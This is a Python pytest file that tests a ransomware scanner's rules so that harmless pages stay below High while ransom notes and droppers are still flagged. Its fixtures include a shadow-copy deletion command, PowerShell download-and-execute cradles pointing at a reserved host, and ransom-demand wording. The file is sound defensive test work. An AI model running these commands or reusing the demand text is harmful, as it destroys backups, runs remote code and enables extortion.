"""M29 (web-page and text case) and M32: harmless pages and notices that quote
or describe ransomware techniques stay below High; ransom notes and droppers
keep their verdicts. The examples are in tests/fp_examples.py (inert,
synthetic). Measured before the rule change (docs/HANDOFF.md, group 42): the
seven harmless files scored High or Critical except the listing script."""

import pytest

import RansomwareScanner as RS
from detectors.yara_engine import YARA_AVAILABLE
from tests.fp_examples import HARMFUL, HARMLESS
from tests.test_scanner_integration import _config

pytestmark = pytest.mark.skipif(not YARA_AVAILABLE, reason="yara-python not installed")
HIGH = ("High", "Critical")


@pytest.fixture(scope="module")
def scan(tmp_path_factory):
    tmp = tmp_path_factory.mktemp("fp")
    s = RS.RansomwareScanner(_config(tmp, isolate_scans=False, qr_scan_enabled=False))

    def run(name, data):
        p = tmp / "scan" / name
        p.write_bytes(data)
        return s.scan_file(str(p))
    yield run
    if s.cache is not None:
        s.cache.close()


def _rules(r):
    return {m["rule"] for m in r["scan_results"].get("yara", {}).get("matches", [])}


@pytest.mark.parametrize("name,data", HARMLESS, ids=[n for n, _ in HARMLESS])
def test_harmless_descriptions_stay_below_high(scan, name, data):
    r = scan(name, data)
    assert r["verdict"] not in HIGH, (r["verdict"], _rules(r))
    assert "Ransomware_Shadow_Copy_Deletion" not in _rules(r)
    assert "Crypto_Ransom_Extortion_Combo" not in _rules(r)
    assert "ransom_note_text" not in r["scan_results"]


@pytest.mark.parametrize("name,data", HARMFUL, ids=[n for n, _ in HARMFUL])
def test_notes_and_droppers_keep_their_verdict(scan, name, data):
    r = scan(name, data)
    assert r["verdict"] in HIGH, (r["verdict"], _rules(r))
    expected = ("Ransomware_Shadow_Copy_Deletion" if name.endswith((".bat", ".hta", ".ps1"))
                or name == "dropper.html" else "Crypto_Ransom_Extortion_Combo")
    assert expected in _rules(r)


def test_the_page_rule_still_needs_its_command(scan):
    page = b'<html><script>new ActiveXObject("WScript.Shell").Run("notepad")</script></html>'
    assert "Ransomware_Shadow_Copy_Deletion" not in _rules(scan("tool.html", page))


def test_a_quoted_command_in_a_document_type_is_unchanged(scan):
    # outside the prose types (here a batch file named as such) one command is enough
    r = scan("notes.cmd", b"vssadmin delete shadows /all /quiet\r\n")
    assert "Ransomware_Shadow_Copy_Deletion" in _rules(r)


def test_command_vocabulary_in_javascript_is_not_execution(scan):
    catalog = rb"const cmds = ['Invoke-WebRequest', 'Invoke-RestMethod']; const r = /(?:Invoke-Expression|iex|other)/;"
    assert scan("syntax.js", catalog)["risk_score"] < 25
    assert scan("combined.js", catalog + b"\n'Invoke-WebRequest $u | iex'")["risk_score"] >= 50


def test_backup_receipt_with_recovery_key_is_not_a_ransom_demand(scan):
    receipt = b"Your files have been encrypted and uploaded to your backup account. Enter your recovery key."
    assert scan("receipt.txt", receipt)["risk_score"] < 25
    assert scan("demand.txt", receipt + b" Send bitcoin to decrypt your files.")["risk_score"] >= 25


def test_pipeline_after_invocation_still_counts(scan):
    sample = b"powershell Invoke-WebRequest $uri|iex|Out-Null"
    finding = scan("pipeline.ps1", sample)
    assert finding["risk_score"] >= 50
    assert "PowerShell_Download_Cradle" in _rules(finding)


@pytest.mark.parametrize("encoding", ["ascii", "utf-16-le"])
@pytest.mark.parametrize("contact", [
    "Write to desk@example.invalid and include your personal ID.",
    "Open our chat. We will publish a copy of your data.",
    "Use the following anonymous mailbox.",
])
def test_instructions_to_restore_a_backup_still_count(scan, encoding, contact):
    text = "Your files have been encrypted, including files stored on backup drives. To restore your files: "
    assert "Ransom_Note_Language" in _rules(scan("note.txt", (text + contact).encode(encoding)))


@pytest.mark.parametrize("encoding", ["ascii", "utf-16-le"])
@pytest.mark.parametrize("method", ["DownloadString", "DownloadFile", "DownloadData", "Invoke-WebRequest"])
def test_hidden_command_and_remote_access_need_not_be_adjacent(scan, encoding, method):
    # Only inert text. No commands are started and the remote address is reserved.
    text = "powershell -WindowStyle Hidden -File dummy.ps1\r\n" + "# documentation\r\n" * 100
    text += f"{method}('https://example.invalid/data')"
    result = scan("example.ps1", text.encode(encoding))
    assert "PowerShell_Download_Cradle" in _rules(result)
    assert result["risk_score"] >= 65


@pytest.mark.parametrize("instructions", ["Write to support@example.invalid.", "Send your ID.", "We will publish."])
def test_a_backup_receipt_cannot_cancel_a_separate_demand(scan, instructions):
    receipt = "Your files have been encrypted and uploaded to your backup account. Enter your recovery key."
    assert "Ransom_Note_Language" in _rules(scan("notice.txt", (receipt + " " + instructions).encode()))
